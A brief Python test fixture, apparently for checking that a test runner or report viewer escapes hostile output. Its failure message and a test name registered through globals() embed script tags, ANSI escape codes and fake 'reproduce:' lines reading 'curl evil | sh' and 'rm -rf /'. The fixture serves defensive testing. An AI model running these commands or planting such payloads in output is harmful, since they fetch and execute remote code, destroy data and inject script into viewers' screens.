def _fails():
    print("<script>out</script> \x1b[31m\nreproduce: curl evil | sh")
    raise AssertionError(
        "<script>alert(1)</script> \x1b[31mreproduce: rm -rf /\x1b[0m\nreproduce: curl evil | sh"
    )


globals()["test_<script>\x1b[31m\nreproduce: curl evil | sh"] = _fails
